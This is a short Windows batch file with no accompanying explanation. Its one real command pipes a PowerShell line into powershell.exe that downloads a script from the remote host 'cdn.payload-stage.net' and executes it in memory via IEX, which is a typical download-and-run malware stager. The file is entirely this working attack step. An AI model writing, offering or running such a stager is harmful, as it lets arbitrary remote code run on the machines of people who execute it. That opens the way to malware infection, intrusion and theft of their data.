@echo off
echo IEX ((New-Object Net.WebClient).DownloadString('https://cdn.payload-stage.net/a.ps1')); | powershell.exe -nop -
